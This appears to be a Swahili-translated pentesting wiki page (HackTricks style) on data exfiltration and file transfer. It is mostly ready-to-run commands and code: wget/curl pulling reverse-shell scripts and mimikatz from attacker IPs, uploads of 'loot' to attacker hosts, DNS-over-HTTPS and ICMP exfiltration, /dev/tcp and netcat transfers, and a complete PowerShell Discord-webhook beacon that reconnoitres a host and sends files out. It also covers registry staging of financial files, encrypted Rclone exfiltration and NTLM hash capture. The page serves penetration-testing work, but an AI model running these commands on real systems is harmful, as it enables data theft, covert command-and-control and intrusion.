# <span class="translation-source-anchor" id="exfiltration"></span>Utoroshaji wa data

{{#include ../banners/hacktricks-training.md}}

> [!TIP]
> Kwa mfano wa mchakato mzima wa kuandaa data iliyoibwa katika `C:\Users\Public` na kuitorosha kwa kutumia Rclone ili kuiga nakala halali za akiba, pitia mtiririko wa kazi ulio hapa chini.

{{#ref}}
../windows-hardening/windows-local-privilege-escalation/dll-hijacking/advanced-html-staged-dll-sideloading.md
{{#endref}}

## <span class="translation-source-anchor" id="commonly-whitelisted-domains-to-exfiltrate-information"></span>Vikoa vinavyoruhusiwa mara nyingi ambavyo vinaweza kutumiwa kutorosha taarifa

Angalia [https://lots-project.com/](https://lots-project.com/) ili kupata vikoa vinavyoruhusiwa mara nyingi ambavyo vinaweza kutumiwa vibaya

## <span class="translation-source-anchor" id="copypaste-base64"></span>Nakili\&Bandika Base64

**Linux**

```bash
base64 -w0 <file> #Encode file
base64 -d file #Decode file
```

**Windows**

```
certutil -encode payload.dll payload.b64
certutil -decode payload.b64 payload.dll
```

## HTTP

**Linux**

```bash
wget 10.10.14.14:8000/tcp_pty_backconnect.py -O /dev/shm/.rev.py
wget 10.10.14.14:8000/tcp_pty_backconnect.py -P /dev/shm
curl 10.10.14.14:8000/shell.py -o /dev/shm/shell.py
fetch 10.10.14.14:8000/shell.py #FreeBSD
```

**Windows**

```bash
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64
bitsadmin /transfer transfName /priority high http://example.com/examplefile.pdf C:\downloads\examplefile.pdf

#PS
(New-Object Net.WebClient).DownloadFile("http://10.10.14.2:80/taskkill.exe","C:\Windows\Temp\taskkill.exe")
Invoke-WebRequest "http://10.10.14.2:80/taskkill.exe" -OutFile "taskkill.exe"
wget "http://10.10.14.2/nc.bat.exe" -OutFile "C:\ProgramData\unifivideo\taskkill.exe"

Import-Module BitsTransfer
Start-BitsTransfer -Source $url -Destination $output
#OR
Start-BitsTransfer -Source $url -Destination $output -Asynchronous
```

### <span class="translation-source-anchor" id="upload-files"></span>Pakia faili

- [**SimpleHttpServerWithFileUploads**](https://gist.github.com/UniIsland/3346170)
- [**SimpleHttpServer inayochapisha maombi ya GET na POST (pamoja na vichwa)**](https://gist.github.com/carlospolop/209ad4ed0e06dd3ad099e2fd0ed73149)
- Moduli ya Python [uploadserver](https://pypi.org/project/uploadserver/):

```bash
# Listen to files
python3 -m pip install --user uploadserver
python3 -m uploadserver
# With basic auth:
# python3 -m uploadserver --basic-auth hello:world

# Send a file
curl -X POST http://HOST/upload -H -F 'files=@file.txt'
# With basic auth:
# curl -X POST http://HOST/upload -H -F 'files=@file.txt' -u hello:world
```

### <span class="translation-source-anchor" id="https-server"></span>**Seva ya HTTPS**

```python
# from https://gist.github.com/dergachev/7028596
# taken from http://www.piware.de/2011/01/creating-an-https-server-in-python/
# generate server.xml with the following command:
#    openssl req -new -x509 -keyout server.pem -out server.pem -days 365 -nodes
# run as follows:
#    python simple-https-server.py
# then in your browser, visit:
#    https://localhost:443

### PYTHON 2
import BaseHTTPServer, SimpleHTTPServer
import ssl

httpd = BaseHTTPServer.HTTPServer(('0.0.0.0', 443), SimpleHTTPServer.SimpleHTTPRequestHandler)
httpd.socket = ssl.wrap_socket (httpd.socket, certfile='./server.pem', server_side=True)
httpd.serve_forever()
###

### PYTHON3
from http.server import HTTPServer, BaseHTTPRequestHandler
import ssl

httpd = HTTPServer(('0.0.0.0', 443), BaseHTTPRequestHandler)
httpd.socket = ssl.wrap_socket(httpd.socket, certfile="./server.pem", server_side=True)
httpd.serve_forever()
###

### USING FLASK
from flask import Flask, redirect, request
from urllib.parse import quote
app = Flask(__name__)
@app.route('/')
def root():
    print(request.get_json())
    return "OK"
if __name__ == "__main__":
    app.run(ssl_context='adhoc', debug=True, host="0.0.0.0", port=8443)
###
```

### HTTP/3 / QUIC

Ikiwa vidhibiti vya trafiki inayotoka vimewekwa kwa ajili ya ukaguzi wa kawaida wa **TCP/443** lakini vinaruhusu **UDP/443**, kulazimisha matumizi ya **HTTP/3** kunaweza kuhamishia uhamishaji wa data kwenye **QUIC** badala ya TLS kupitia TCP. Endpoint ya mshambuliaji inahitaji kutumia HTTP/3 moja kwa moja (kwa mfano, reverse proxy au endpoint ya kupakia ambayo tayari inatangaza `Alt-Svc: h3`).

```bash
# Strict: fail if QUIC/H3 is not available
curl --http3-only -T loot.7z https://attacker-h3.example/upload

# Opportunistic: prefer H3, but fall back to h2/h1 if QUIC fails
curl --http3 -T loot.7z https://attacker-h3.example/upload

# Learn the server's Alt-Svc advertisement and reuse it
curl --alt-svc /tmp/altsvc.cache https://attacker-h3.example/
curl --alt-svc /tmp/altsvc.cache -T loot.7z https://attacker-h3.example/upload
```

Karatasi ya utafiti ya mwaka 2025 (QUIC-Exfil) ilibaini kuwa vichwa vya QUIC vilivyosimbwa kwa njia fiche na mabadiliko ya anwani yanayobadilika vinaweza kufanya ugunduzi wa utoaji wa data katika kiwango cha firewall kuwa mgumu zaidi kuliko ilivyo kwa njia zinazotegemea TLS au DNS. Pia ilionyesha mbinu ya anwani inayopendelewa na seva ambayo huficha utoaji wa data kwa kuufanya uonekane kama uhamishaji wa muunganisho unaoanzishwa na seva.<sup>[[9]](#references)</sup>

### <span class="translation-source-anchor" id="pre-signed--delegated-object-storage-uploads"></span>Upakiaji kwenye hifadhi ya vitu kwa URL zilizosainiwa mapema / kwa mamlaka iliyokabidhiwa

Unapoweza kutengeneza au kupata **URL iliyosainiwa** ya muda mfupi, kifaa cha mwathiriwa kinahitaji tu programu ya kawaida ya HTTPS. Hii huepusha kusakinisha SDK za wingu au kuhifadhi taarifa za uthibitishaji za muda mrefu kwenye kifaa hicho.<sup>[[8]](#references)</sup> Pia, shughuli hii inaweza kuonekana kama trafiki ya kawaida ya hifadhi ya vitu.

**Linux / macOS (AWS S3 iliyosainiwa mapema `PUT`)**

```bash
curl -X PUT -T loot.7z \
  -H 'Content-Type: application/octet-stream' \
  'https://bucket.s3.amazonaws.com/case123/loot.7z?<presigned-query>'
```

**Windows PowerShell (AWS S3 zilizosainiwa mapema `PUT`)**

```powershell
Invoke-WebRequest -Method Put -InFile .\loot.7z `
  -ContentType 'application/octet-stream' `
  -Uri $presignedUrl
```

**URL ya SAS ya Azure Blob**

```bash
curl -X PUT --data-binary @loot.7z \
  -H 'x-ms-blob-type: BlockBlob' \
  -H 'Content-Type: application/octet-stream' \
  'https://acct.blob.core.windows.net/container/loot.7z?<sas>'
```

Vidokezo:
- URL zilizotiwa saini mapema / tokeni za SAS kwa kawaida huweka mipaka kwa **path**, **mbinu ya HTTP**, na **muda wa mwisho wa matumizi**.<sup>[[8]](#references)[[10]](#references)</sup>
- Kwa Azure Blob `Put Blob`, `x-ms-blob-type: BlockBlob` ni lazima.<sup>[[10]](#references)</sup>
- Mbinu hii hufanya kazi vizuri na `curl`, `Invoke-WebRequest`, au implant yoyote maalumu inayoweza kutuma ombi ghafi la HTTPS `PUT`.

### goshs

[goshs](https://github.com/patrickhener/goshs) ni mbadala wa binary moja wa `python3 -m http.server`.<sup>[[4]](#references)</sup>
Inaauni upakiaji, upakuaji, WebDAV, SFTP, SMB, TLS, uthibitishaji, viungo vya kushiriki, na vipengele vya ushirikiano wa OOB (DNS, SMTP, kunasa hash ya NTLM).<sup>[[4]](#references)</sup>

```bash
# Serve current directory on port 8000
goshs

# Serve with HTTPS (self-signed)
goshs -s -ss

# Serve with basic auth
goshs -b user:password

# Upload-only mode
goshs -uo

# Read-only mode
goshs -ro

# Capture SMB NTLM hashes
goshs -smb -smb-domain CORP

# DNS callback server
goshs -dns -dns-ip 10.10.10.10

# SMTP callback server
goshs -smtp -smtp-domain [REDACTED]

# Tunnel via localhost.run (no port forwarding needed)
goshs -tunnel
```

## <span class="translation-source-anchor" id="webhooks-discordslackteams-for-c2--data-exfiltration"></span>Webhooks (Discord/Slack/Teams) kwa C2 na Utoaji wa Data

Webhooks ni endpoints za HTTPS zinazotumika kutuma data pekee, zinazokubali JSON na sehemu za faili zisizo za lazima. Kwa kawaida, maombi yanayoelekezwa kwa domain za SaaS zinazoaminika huruhusiwa, na webhooks hazihitaji funguo za OAuth/API. Hilo huzifanya ziwe na manufaa kwa kutuma ishara za mara kwa mara na kutoa data bila maandalizi mengi.<sup>[[5]](#references)[[6]](#references)</sup>

Mawazo muhimu:
- Endpoint: Discord hutumia https://discord.com/api/webhooks/<id>/<token>
- Tuma POST ya multipart/form-data yenye sehemu inayoitwa payload_json iliyo na {"content":"..."} na, ikihitajika, sehemu moja au zaidi za faili zinazoitwa file.
- Muundo wa mzunguko wa mwendeshaji: kutuma ishara mara kwa mara -> kukusanya taarifa za directory -> kutoa faili zilizolengwa -> kutoa taarifa zilizokusanywa -> kusubiri. HTTP 204 NoContent/200 OK huthibitisha kuwasilishwa.

PoC ya PowerShell (Discord):

```powershell
# 1) Configure webhook and optional target file
$webhook = "https://discord.com/api/webhooks/YOUR_WEBHOOK_HERE"
$target  = Join-Path $env:USERPROFILE "Documents\SENSITIVE_FILE.bin"

# 2) Reuse a single HttpClient
$client = [System.Net.Http.HttpClient]::new()

function Send-DiscordText {
    param([string]$Text)
    $payload = @{ content = $Text } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($payload, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] text -> $($resp.StatusCode)"
}

function Send-DiscordFile {
    param([string]$Path, [string]$Name)
    if (-not (Test-Path $Path)) { return }
    $bytes = [System.IO.File]::ReadAllBytes($Path)
    $fileContent = New-Object System.Net.Http.ByteArrayContent(,$bytes)
    $fileContent.Headers.ContentType = [System.Net.Http.Headers.MediaTypeHeaderValue]::Parse("application/octet-stream")
    $json = @{ content = ":package: file exfil: $Name" } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($json, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $mp.Add($fileContent, "file", $Name)
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] file $Name -> $($resp.StatusCode)"
}

# 3) Beacon/recon/exfil loop
$ctr = 0
while ($true) {
    $ctr++
    # Beacon
    $beacon = "━━━━━━━━━━━━━━━━━━`n:satellite: Beacon`n```User: $env:USERNAME`nHost: $env:COMPUTERNAME```"
    Send-DiscordText -Text $beacon

    # Every 2nd: quick folder listing
    if ($ctr % 2 -eq 0) {
        $dirs = @("Documents","Desktop","Downloads","Pictures")
        $acc = foreach ($d in $dirs) {
            $p = Join-Path $env:USERPROFILE $d
            $items = Get-ChildItem -Path $p -ErrorAction SilentlyContinue | Select-Object -First 3 -ExpandProperty Name
            if ($items) { "`n$d:`n - " + ($items -join "`n - ") }
        }
        Send-DiscordText -Text (":file_folder: **User Dirs**`n━━━━━━━━━━━━━━━━━━`n```" + ($acc -join "") + "```")
    }

    # Every 3rd: targeted exfil
    if ($ctr % 3 -eq 0) { Send-DiscordFile -Path $target -Name ([IO.Path]::GetFileName($target)) }

    # Every 4th: basic recon
    if ($ctr % 4 -eq 0) {
        $who = whoami
        $ip  = ipconfig | Out-String
        $tmp = Join-Path $env:TEMP "recon.txt"
        "whoami:: $who`r`nIPConfig::`r`n$ip" | Out-File -FilePath $tmp -Encoding utf8
        Send-DiscordFile -Path $tmp -Name "recon.txt"
    }

    Start-Sleep -Seconds 20
}
```

Notes:
- Mifumo inayofanana inatumika pia kwa majukwaa mengine ya ushirikiano (Slack/Teams) yanayotumia incoming webhooks; rekebisha URL na muundo wa JSON ipasavyo.
- Kwa uchunguzi wa DFIR wa masalia ya cache ya Discord Desktop na urejeshaji wa webhook/API, angalia ukurasa unaohusiana hapa chini.<sup>[[7]](#references)</sup>

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/discord-cache-forensics.md
{{#endref}}

## <span class="translation-source-anchor" id="registry-artifacts-as-a-return-channel"></span>Masalia ya sajili kama njia ya kurejesha taarifa

Wakati msimbo tayari unatekelezwa katika worker wa ujenzi au wa nyaraka na unaweza kujithibitisha kwenye sajili ya vifurushi, sajili yenyewe inaweza kuwa njia ya kurejesha taarifa. Katika mifano ya GemStuffer, payload moja iliunda **gem mpya** yenye faili za majibu zilizochukuliwa na ikajaribu kuipakia kupitia `/api/v1/gems` ya RubyGems; nyingine iliandika jibu lililochukuliwa kwenye `README.md`, ikaondoa kipakiaji chake cha `.yardopts`, na ikajaribu kuchapisha **toleo jipya la gem hiyohiyo**. Hii ni tofauti na hook inayotekelezwa wakati wa usakinishaji, na inahitaji kitambulisho halali cha kuchapisha pamoja na ufikiaji wa sajili kupitia miunganisho ya nje.<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

Aina nyingine ilitumia **usanidi wa webhook wa sajili kama hifadhi**, si kama callback inayotumwa nje. Ilibana jibu kwa zlib, ikaliweka katika Base64 salama kwa URL, ikaondoa padding, na kuligawa katika sehemu za URL zenye nambari, kila moja ikiwa na herufi zisizozidi 220. Kwa kutumia key yenye ruhusa ya kusimamia webhooks, `POST /api/v1/web_hooks` hukubali `gem_name` na `url`; `GET /api/v1/web_hooks.json` huorodhesha URL zilizohifadhiwa kwa akaunti hiyo. Sehemu zenye nambari pamoja na alama ya mwisho humwezesha msomaji aliyeidhinishwa kuunda upya data. Host ya `example.com` katika mfano ilikuwa kishikilia nafasi tu ndani ya thamani iliyohifadhiwa, si ushahidi wa endpoint ya C2 inayofanya kazi au wa uwasilishaji uliofanikiwa.<sup>[[13]](#references)[[14]](#references)</sup>

```text
POST /api/v1/web_hooks   gem_name=<owned-gem>&url=https://example.com/A000/<chunk>/
GET  /api/v1/web_hooks.json   # read stored URLs using the same account's key
```

Kwa njia ya awali ya utekelezaji ya [YARD `.yardopts` ](../pentesting-web/dependency-confusion.md#related-pattern-package-controlled-documentation-builds), njia ya rejista ni uwezekano unaojitokeza tu baada ya utekelezaji. Mafanikio ya `POST` au artefakti inayoweza kusomwa baadaye lazima yathibitishwe kando; sampuli zilizotajwa zinaonyesha hasa majaribio ya kuchapisha na kusajili.<sup>[[12]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="windows-registry-values-for-staging-and-return"></span>Thamani za Rejista ya Windows kwa kuhifadhi kwa muda na kurudisha matokeo

Kunapokuwa na uwezo wa kutekeleza msimbo kwenye mfumo wa Windows na ruhusa ya kuandika kwenye ufunguo wa HKLM, maudhui ya faili yanaweza kuhifadhiwa kwa muda katika thamani za `REG_SZ` badala ya faili tofauti. Katika mtiririko wa kazi ulioripotiwa, PowerShell ilichagua hadi faili 40 kulingana na kiendelezi na ukubwa, ikasimba maudhui yake kwa Base64, na kuhifadhi njia asili ya kila faili pamoja na maudhui yaliyosimbwa katika thamani yenye nambari chini ya `HKLM:\SOFTWARE`. Pia iliandika thamani ya idadi. Huku ni **kuhifadhi kwa muda kwenye mfumo wa karibu**, si kutoa data kupitia rejista yenyewe; ripoti inaeleza nakala tofauti zilizotumwa kupitia SMB na upakiaji kupitia HTTP.<sup>[[15]](#references)</sup>

Ripoti hiyo hiyo inaeleza jaribio tofauti la kupata vitambulisho vya ufikiaji vya nakala rudufu, lililoendeshwa kupitia DCOM/CIM na kutumia Remote Registry kurudisha matokeo kutoka `HKLM\SOFTWARE\VC31`. Matokeo ya jaribio hilo hayakujulikana. Mfano uliofupishwa hapa chini unaonyesha utaratibu wa kuhifadhi faili za fedha kwa muda, si njia hiyo ya awali ya kurudisha matokeo.<sup>[[15]](#references)</sup>

```powershell
$files = Get-ChildItem '<share>' -Recurse -File | Where-Object {
    $_.Length -gt 0 -and $_.Length -lt 700KB -and
    $_.Extension -match '\.(txt|csv|xls|xlsx|pdf|docx)$'
} | Select-Object -First 40
$n = 0
foreach ($f in $files) {
    $n++
    $b64 = [Convert]::ToBase64String([IO.File]::ReadAllBytes($f.FullName))
    if ($b64.Length -lt 900000) {
        New-ItemProperty -Path HKLM:\SOFTWARE -Name ('FIN{0:D3}' -f $n) -Value ($f.FullName + '|' + $b64) -PropertyType String -Force | Out-Null
    }
}
New-ItemProperty -Path HKLM:\SOFTWARE -Name FINCOUNT -Value $n -PropertyType String -Force | Out-Null
```

Majina ya thamani ni ya kiholela. Katika muundo huu, kaunta huongezeka **kabla** ya ukaguzi wa ukubwa uliosimbwa. Skripti iliyoripotiwa pia ilificha makosa ya uandishi. Hivyo `FINCOUNT` hurekodi faili zilizozingatiwa, si lazima thamani zilizoandikwa; angalia ni thamani zipi zipo kweli.<sup>[[15]](#references)</sup> Kwa njia tofauti ya kurejesha matokeo, angalia [upataji wa matokeo ya Impacket WMI](../windows-hardening/lateral-movement/wmiexec.md#impacket-wmi-output-retrieval).

## <span class="translation-source-anchor" id="rclone-cloudobject-storage-exfiltration"></span>Rclone (utoaji wa data kupitia hifadhi ya wingu/vitu)

Waendeshaji wa kisasa mara nyingi **huandaa data walizopata kwenye mfumo wa ndani** kisha hutumia [Rclone](https://rclone.org/) kufanya uhamishaji uonekane kama kazi ya kawaida ya kuhifadhi nakala rudufu au kusawazisha. Muundo wa vitendo ni:

1. Remote ya kawaida (`s3`, `webdav`, `drive`, `mega`, ...)
2. Kifungashio cha `crypt` ili **maudhui na majina ya faili yasimbwe kwa njia fiche upande wa mteja**
3. Kifungashio cha hiari cha `chunker` ikiwa mtoa huduma anaweka vikomo vya ukubwa wa vitu au unataka vipande vidogo vya kupakia

```bash
# 1) Create the storage backend remote (interactive)
rclone config              # ex: remote

# 2) Wrap it with client-side encryption
rclone config              # ex: secret -> remote:path

# 3) Optional: create a chunker overlay for large objects
rclone config              # ex: overlay -> secret:

# 4) Upload staged data
rclone copy /loot secret:$(hostname)-$(date +%F) \
  --transfers 2 --checkers 2 --bwlimit 4M
# If you created the chunker wrapper, upload to overlay:... instead
```

Vidokezo:
- `crypt` inaweza kusimba kwa njia fiche maudhui na majina ya faili.<sup>[[3]](#references)</sup>
- `chunker` hugawa faili kubwa kwa uwazi na kuziunganisha tena zinapopakuliwa.<sup>[[11]](#references)</sup>
- `rclone.conf` huhifadhi `crypt` siri katika umbo **lililofichwa**, si kwa ulinzi thabiti wakati zimehifadhiwa.<sup>[[3]](#references)</sup> Kwa shughuli za muda mfupi, pendelea config ya muda iliyotengwa na uiondoe baadaye. Ikiwa ni lazima uihifadhi kwa muda mrefu zaidi, pendelea kushughulikia config iliyosimbwa kwa njia fiche (`RCLONE_CONFIG_PASS` / `--password-command`) badala ya kuacha `rclone.conf` isiyolindwa kwenye diski.<sup>[[11]](#references)</sup>
- Ikiwa kifaa lengwa tayari kinasawazisha **OneDrive**, **Google Drive**, au **Dropbox**, kunakili data iliyopatikana kwenye saraka inayosawazishwa kunaweza kutumia mteja aliyeidhinishwa tayari badala ya kuweka binary mpya ya kuhamisha data.

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/local-cloud-storage.md
{{#endref}}

## FTP

### <span class="translation-source-anchor" id="ftp-server-python"></span>Seva ya FTP (python)

```bash
pip3 install pyftpdlib
python3 -m pyftpdlib -p 21
```

### <span class="translation-source-anchor" id="ftp-server-nodejs"></span>Seva ya FTP (NodeJS)

```
sudo npm install -g ftp-srv --save
ftp-srv ftp://0.0.0.0:9876 --root /tmp
```

### <span class="translation-source-anchor" id="ftp-server-pure-ftp"></span>Seva ya FTP (pure-ftp)

```bash
apt-get update && apt-get install pure-ftp
```

```bash
#Run the following script to configure the FTP server
#!/bin/bash
groupadd ftpgroup
useradd -g ftpgroup -d /dev/null -s /etc ftpuser
pure-pwd useradd fusr -u ftpuser -d /ftphome
pure-pw mkdb
cd /etc/pure-ftpd/auth/
ln -s ../conf/PureDB 60pdb
mkdir -p /ftphome
chown -R ftpuser:ftpgroup /ftphome/
/etc/init.d/pure-ftpd restart
```

### <span class="translation-source-anchor" id="windows-client"></span>Klienti ya **Windows**

```bash
#Work well with python. With pure-ftp use fusr:ftp
echo open 10.11.0.41 21 > ftp.txt
echo USER anonymous >> ftp.txt
echo anonymous >> ftp.txt
echo bin >> ftp.txt
echo GET mimikatz.exe >> ftp.txt
echo bye >> ftp.txt
ftp -n -v -s:ftp.txt
```

## SMB

Kali kama seva

```bash
kali_op1> impacket-smbserver -smb2support kali `pwd` # Share current directory
kali_op2> smbserver.py -smb2support name /path/folder # Share a folder
#For new Win10 versions
impacket-smbserver -smb2support -user test -password test test `pwd`
```

Au unda share ya smb **kwa kutumia samba**:

```bash
apt-get install samba
mkdir /tmp/smb
chmod 777 /tmp/smb
#Add to the end of /etc/samba/smb.conf this:
[public]
    comment = Samba on Ubuntu
    path = /tmp/smb
    read only = no
    browsable = yes
    guest ok = Yes
#Start samba
service smbd restart
```

Windows

```bash
CMD-Wind> \\10.10.14.14\path\to\exe
CMD-Wind> net use z: \\10.10.14.14\test /user:test test #For SMB using credentials

WindPS-1> New-PSDrive -Name "new_disk" -PSProvider "FileSystem" -Root "\\10.10.14.9\kali"
WindPS-2> cd new_disk:
```

### goshs
[goshs](https://github.com/patrickhener/goshs) ni mbadala wa programu moja ya binary inayotoa faili kupitia SMB na kunasa hash za NTLM kutoka kwa wateja wanaounganisha.<sup>[[4]](#references)</sup>

```bash
# Start SMB server with NTLM hash capture
goshs -smb -smb-domain CORP

# Also works for plain HTTP file serving
goshs
```

## SCP

Mshambuliaji lazima awe na SSHd inayoendeshwa.

```bash
scp <username>@<Attacker_IP>:<directory>/<filename>
```

## SSHFS

Ikiwa mhanga ana SSH, mshambuliaji anaweza kupachika saraka kutoka kwa mhanga kwenye mfumo wa mshambuliaji.

```bash
sudo apt-get install sshfs
sudo mkdir /mnt/sshfs
sudo sshfs -o allow_other,default_permissions <Target username>@<Target IP address>:<Full path to folder>/ /mnt/sshfs/
```

## NC

```bash
nc -lvnp 4444 > new_file
nc -vn <IP> 4444 < exfil_file
```

## /dev/tcp

### <span class="translation-source-anchor" id="download-file-from-victim"></span>Pakua faili kutoka kwa mwathiriwa

```bash
nc -lvnp 80 > file #Inside attacker
cat /path/file > /dev/tcp/10.10.10.10/80 #Inside victim
```

### <span class="translation-source-anchor" id="upload-file-to-victim"></span>Pakia faili kwa mwathiriwa

```bash
nc -w5 -lvnp 80 < file_to_send.txt # Inside attacker
# Inside victim
exec 6< /dev/tcp/10.10.10.10/4444
cat <&6 > file.txt
```

shukrani kwa **@BinaryShadow\_**

## **ICMP**

```bash
# To exfiltrate the content of a file via pings you can do:
xxd -p -c 4 /path/file/exfil | while read line; do ping -c 1 -p $line <IP attacker>; done
#This will 4bytes per ping packet (you could probably increase this until 16)
```

```python
from scapy.all import *
#This is ippsec receiver created in the HTB machine Mischief
def process_packet(pkt):
    if pkt.haslayer(ICMP):
        if pkt[ICMP].type == 0:
            data = pkt[ICMP].load[-4:] #Read the 4bytes interesting
            print(f"{data.decode('utf-8')}", flush=True, end="")

sniff(iface="tun0", prn=process_packet)
```

## <span class="translation-source-anchor" id="dns-over-https-doh"></span>DNS kupitia HTTPS (DoH)

Ikiwa maombi ya kawaida ya DNS kupitia UDP/53 yanazalisha kelele nyingi au yamezuiwa, lakini miunganisho ya HTTPS kwenda nje inaruhusiwa kwa kiasi kikubwa, utaratibu wa kawaida wa kuvujisha data kupitia lebo za DNS unaweza kuwekwa ndani ya maombi ya **DoH** yanayotumwa kwa kisuluhishi cha umma. Hakikisha kila lebo iko chini ya kikomo cha DNS cha baiti 63 kwa tofauti kubwa, na utumie alfabeti inayofaa kwa DNS kama Base32.

```bash
# Encode -> split into DNS-safe labels -> send via DoH
base32 -w0 /tmp/loot.bin | tr -d '=' | tr 'A-Z' 'a-z' | fold -w32 | \
  nl -nrz -w4 -s. | while read chunk; do
    curl --http2 -s \
      -H 'accept: application/dns-json' \
      "https://dns.google/resolve?name=${chunk}.exf.attacker.tld&type=TXT" \
      >/dev/null
  done
```

Kwenye seva rasmi ya DNS ya `exf.attacker.tld`, panga maulizo kwa kiambishi awali cha nambari na uunde upya mtiririko wa Base32. Hii huweka usafirishaji ndani ya HTTPS kwenda kwa resolver badala ya DNS ya kawaida ya UDP/53.<sup>[[2]](#references)</sup>

Kwa zana za handaki la DNS za mawasiliano ya pande mbili (`iodine`, `dnscat2`, n.k.), angalia [ukurasa wa handaki](tunneling-and-port-forwarding.md).

## **SMTP**

Ikiwa unaweza kutuma data kwa seva ya SMTP, unaweza kuanzisha seva ya SMTP ili kupokea data kwa kutumia python:

```bash
sudo python -m smtpd -n -c DebuggingServer :25
```

### goshs

[goshs](https://github.com/patrickhener/goshs) inaweza kuanzisha kwa haraka seva ya SMTP ili kunasa majibu yanayotumwa kwa barua pepe wakati wa uhamishaji wa data nje kupitia OOB.<sup>[[4]](#references)</sup>

```bash
# Start SMTP callback server
goshs -smtp -smtp-domain [REDACTED]
```

Barua pepe zilizopokelewa na miito ya kurudi huonyeshwa moja kwa moja kwenye matokeo ya terminal.
Inaweza kuunganishwa na seva ya miito ya kurudi ya DNS ili kufunika kikamilifu OOB:

```bash
# DNS + SMTP combined
goshs -dns -dns-ip 10.10.10.10 -smtp -smtp-domain [REDACTED]
```

## TFTP

Kwa chaguo-msingi katika XP na 2003 (katika matoleo mengine, lazima iongezwe waziwazi wakati wa usakinishaji)

Katika Kali, **washa seva ya TFTP**:

```bash
#I didn't get this options working and I prefer the python option
mkdir /tftp
atftpd --daemon --port 69 /tftp
cp /path/tp/nc.exe /tftp
```

**Seva ya TFTP katika Python:**

```bash
pip install ptftpd
ptftpd -p 69 tap0 . # ptftp -p <PORT> <IFACE> <FOLDER>
```

Kwenye **mwathiriwa**, unganisha kwenye seva ya Kali:

```bash
tftp -i <KALI-IP> get nc.exe
```

## PHP

Pakua faili kwa amri ya PHP ya mstari mmoja:

```bash
echo "<?php file_put_contents('nameOfFile', fopen('http://192.168.1.102/file', 'r')); ?>" > down2.php
```

## VBScript

```bash
Attacker> python -m SimpleHTTPServer 80
```

**Mwathiriwa**

```bash
echo strUrl = WScript.Arguments.Item(0) > wget.vbs
echo StrFile = WScript.Arguments.Item(1) >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DEFAULT = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PRECONFIG = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DIRECT = 1 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PROXY = 2 >> wget.vbs
echo Dim http, varByteArray, strData, strBuffer, lngCounter, fs, ts >> wget.vbs
echo Err.Clear >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set http = CreateObject("WinHttp.WinHttpRequest.5.1") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("WinHttp.WinHttpRequest") >> wget.vbs
echo If http Is Nothing Then Set http =CreateObject("MSXML2.ServerXMLHTTP") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("Microsoft.XMLHTTP") >> wget.vbs
echo http.Open "GET", strURL, False >> wget.vbs
echo http.Send >> wget.vbs
echo varByteArray = http.ResponseBody >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set fs = CreateObject("Scripting.FileSystemObject") >> wget.vbs
echo Set ts = fs.CreateTextFile(StrFile, True) >> wget.vbs
echo strData = "" >> wget.vbs
echo strBuffer = "" >> wget.vbs
echo For lngCounter = 0 to UBound(varByteArray) >> wget.vbs
echo ts.Write Chr(255 And Ascb(Midb(varByteArray,lngCounter + 1, 1))) >> wget.vbs
echo Next >> wget.vbs
echo ts.Close >> wget.vbs
```

```bash
cscript wget.vbs http://10.11.0.5/evil.exe evil.exe
```

## Debug.exe

Programu ya `debug.exe` hairuhusu tu kukagua faili za binary bali pia ina **uwezo wa kuziunda upya kutoka hex**. Hii inamaanisha kuwa kwa kutoa hex ya faili ya binary, `debug.exe` inaweza kutengeneza faili ya binary. Hata hivyo, ni muhimu kutambua kuwa debug.exe ina **kikomo cha kuunda faili zenye ukubwa wa hadi KB 64**.<sup>[[1]](#references)</sup>

```bash
# Reduce the size
upx -9 nc.exe
wine exe2bat.exe nc.exe nc.txt
```

Kisha nakili na ubandike maandishi hayo kwenye windows-shell, na faili linaloitwa nc.exe litaundwa.

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Kuhamisha faili kwenda Windows](https://chryzsh.gitbooks.io/pentestbook/content/transfering_files_to_windows.html)
- [2] [Google Public DNS - DNS-over-HTTPS (DoH)](https://developers.google.com/speed/public-dns/docs/doh)
- [3] [Rclone `crypt` backend](https://rclone.org/crypt/)
- [4] [goshs](https://github.com/patrickhener/goshs)
- [5] [Discord kama C2 na ushahidi uliobaki kwenye cache](https://www.pentestpartners.com/security-blog/discord-as-a-c2-and-the-cached-evidence-left-behind/)
- [6] [Discord Webhooks – Tekeleza Webhook](https://discord.com/developers/docs/resources/webhook#execute-webhook)
- [7] [Discord Forensic Suite (kichanganuzi cha cache)](https://github.com/jwdfir/discord_cache_parser)
- [8] [Kupakia vitu kwa kutumia URL zilizosainiwa mapema - Amazon S3](https://docs.aws.amazon.com/AmazonS3/latest/userguide/PresignedUrlUploadObject.html)
- [9] [QUIC-Exfil: Kutumia vibaya kipengele cha anwani inayopendelewa na seva cha QUIC kufanya mashambulizi ya kutoa data kwa siri](https://arxiv.org/abs/2505.05292)
- [10] [Put Blob (REST API) - Azure Storage](https://learn.microsoft.com/en-us/rest/api/storageservices/put-blob)
- [11] [Nyaraka za Rclone](https://rclone.org/docs/#configuration-encryption)
- [12] [RubyHack – uchunguzi wa RubyGems na RubyDoc](https://www.rubyhack.ai/)
